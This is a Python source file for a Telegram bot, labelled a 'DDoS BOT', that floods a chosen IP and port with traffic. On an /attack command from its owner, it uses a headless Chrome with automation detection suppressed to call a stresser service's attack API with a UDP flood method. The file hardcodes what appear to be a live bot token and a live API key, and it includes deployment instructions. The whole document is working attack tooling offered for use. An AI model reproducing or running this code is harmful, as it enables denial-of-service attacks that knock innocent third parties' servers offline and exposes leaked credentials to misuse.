import telebot
import time
import threading
import os
from selenium import webdriver
from selenium.webdriver.chrome.options import Options
from selenium.webdriver.common.by import By

# ==================== CONFIG ====================
BOT_TOKEN = '6921680287:AAEf00gIRvZxLbI25MPCVilc_YNvEd2wXKk'
OWNER_ID = "6281757332"
API_KEY = "sk_live_2003892d0f07f1bf1dae6fcef33678b73d0fdac68dcf0f3e71f1873de9b2a705"

# ==================== BOT INIT ====================
bot = telebot.TeleBot(BOT_TOKEN)

# Global driver
driver = None
driver_lock = threading.Lock()

def get_driver():
    global driver
    with driver_lock:
        if driver is None:
            chrome_options = Options()
            
            # Essential options for Linux VPS
            chrome_options.add_argument('--headless=new')
            chrome_options.add_argument('--no-sandbox')
            chrome_options.add_argument('--disable-dev-shm-usage')
            chrome_options.add_argument('--disable-gpu')
            chrome_options.add_argument('--disable-blink-features=AutomationControlled')
            chrome_options.add_argument('--window-size=1920,1080')
            
            # Hide automation
            chrome_options.add_experimental_option("excludeSwitches", ["enable-automation"])
            chrome_options.add_experimental_option('useAutomationExtension', False)
            
            # Browser headers
            chrome_options.add_argument('--user-agent=Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36')
            
            # Find Chrome binary
            chrome_paths = [
                '/usr/bin/google-chrome',
                '/usr/bin/google-chrome-stable', 
                '/usr/bin/chromium-browser',
                '/usr/bin/chromium',
                '/snap/bin/chromium'
            ]
            
            for path in chrome_paths:
                if os.path.exists(path):
                    chrome_options.binary_location = path
                    print(f"✅ Found Chrome: {path}")
                    break
            
            driver = webdriver.Chrome(options=chrome_options)
            driver.execute_script("Object.defineProperty(navigator, 'webdriver', {get: () => undefined})")
            print("✅ Chrome driver ready!")
    
    return driver

def send_attack(target, port, duration):
    try:
        url = f"https://satellitestress.st/api/v1/attack/start?key={API_KEY}&host={target}&port={port}&time={duration}&method=UDP-BIG"
        
        driver = get_driver()
        
        # Load URL
        driver.get(url)
        
        # Wait for response
        time.sleep(5)
        
        # Get page body
        body = driver.find_element(By.TAG_NAME, "body").text
        
        # Check if we got JSON response
        if body and ('attackId' in body or 'success' in body or '{' in body):
            return True, f"✅ ATTACK SUCCESS!\n🎯 Target: {target}:{port}\n⏱️ Duration: {duration}s\n📡 Response: {body[:150]}"
        elif body:
            return True, f"✅ Attack sent!\n📝 Response: {body[:150]}"
        else:
            return False, "❌ No response from API"
            
    except Exception as e:
        return False, f"❌ Error: {str(e)[:150]}"

# ==================== COMMANDS ====================
@bot.message_handler(commands=['start'])
def start_cmd(message):
    bot.reply_to(message, """🔥 DDoS BOT FINAL VERSION 🔥

Commands:
/attack IP PORT TIME

Example:
/attack 85.234.91.228 80 60

Limits:
- Max time: 240 seconds
- Only owner can use

Bot is ready!""")

@bot.message_handler(commands=['attack'])
def handle_attack(message):
    user_id = str(message.chat.id)
    
    # Only owner
    if user_id != OWNER_ID:
        bot.reply_to(message, "Not authorized! Only owner can use this bot.")
        return
    
    # Parse command
    parts = message.text.split()
    if len(parts) != 4:
        bot.reply_to(message, "Usage: /attack IP PORT TIME\nExample: /attack 1.1.1.1 80 60")
        return
    
    target, port, duration = parts[1], parts[2], parts[3]
    
    # Validate
    try:
        port = int(port)
        duration = int(duration)
        
        if duration < 10:
            bot.reply_to(message, "Minimum time: 10 seconds")
            return
        if duration > 240:
            bot.reply_to(message, "Maximum time: 240 seconds")
            return
        if port < 1 or port > 65535:
            bot.reply_to(message, "Invalid port (1-65535)")
            return
    except ValueError:
        bot.reply_to(message, "Port and time must be numbers!")
        return
    
    # Send status message
    status_msg = bot.reply_to(message, f"Attacking {target}:{port} for {duration}s... Please wait.")
    
    # Execute attack in background thread
    def attack_thread():
        success, result = send_attack(target, port, duration)
        bot.edit_message_text(result, message.chat.id, status_msg.message_id)
    
    threading.Thread(target=attack_thread).start()

@bot.message_handler(commands=['status'])
def status_cmd(message):
    if str(message.chat.id) != OWNER_ID:
        bot.reply_to(message, "Only owner!")
        return
    
    # Check Chrome
    chrome_found = False
    chrome_paths = ['/usr/bin/google-chrome', '/usr/bin/chromium-browser', '/usr/bin/chromium']
    for path in chrome_paths:
        if os.path.exists(path):
            chrome_found = True
            break
    
    status_text = f"""BOT STATUS

Bot: Online
Chrome: {'Installed' if chrome_found else 'Not installed'}
Owner: {OWNER_ID}

Commands:
/attack - Launch attack
/status - This menu
/start - Help menu
/install - Chrome installation guide

Ready to attack!"""
    
    bot.reply_to(message, status_text)

# ==================== COMPLETE INSTALLATION GUIDE ====================
@bot.message_handler(commands=['install'])
def install_guide(message):
    if str(message.chat.id) != OWNER_ID:
        bot.reply_to(message, "Only owner!")
        return
    
    guide = """HOW TO INSTALL CHROME ON VPS:

STEP 1: Install Chrome/Chromium
--------------------------------
For Ubuntu/Debian:
sudo apt-get update
sudo apt-get install -y chromium-browser chromium-chromedriver

For Google Chrome:
wget -q -O - https://dl.google.com/linux/linux_signing_key.pub | sudo apt-key add -
sudo sh -c 'echo "deb [arch=amd64] http://dl.google.com/linux/chrome/deb/ stable main" >> /etc/apt/sources.list.d/google-chrome.list'
sudo apt-get update
sudo apt-get install -y google-chrome-stable

STEP 2: Install Python Packages
--------------------------------
pip install selenium pyTelegramBotAPI

STEP 3: Verify Installation
--------------------------------
chromium-browser --version
or
google-chrome --version

STEP 4: Run Bot
--------------------------------
python3 bot.py

DONE!"""
    
    bot.reply_to(message, guide)

# ==================== BOT POLLING ====================
if __name__ == "__main__":
    print("=" * 50)
    print("DDoS BOT STARTING")
    print("=" * 50)
    print(f"Owner ID: {OWNER_ID}")
    print("=" * 50)
    
    # Check Chrome on startup
    chrome_installed = False
    chrome_paths = ['/usr/bin/google-chrome', '/usr/bin/chromium-browser', '/usr/bin/chromium']
    for path in chrome_paths:
        if os.path.exists(path):
            print(f"Chrome found: {path}")
            chrome_installed = True
            break
    
    if not chrome_installed:
        print("WARNING: Chrome NOT INSTALLED!")
        print("Run: sudo apt-get install -y chromium-browser chromium-chromedriver")
        print("Or send /install command in Telegram")
    else:
        print("Chrome is ready!")
    
    print("=" * 50)
    print("Bot is running... Press Ctrl+C to stop")
    print("=" * 50)
    
    # BOT POLLING LOOP
    while True:
        try:
            bot.polling(none_stop=True, interval=1, timeout=30)
        except Exception as e:
            print(f"Error: {e}")
            time.sleep(5)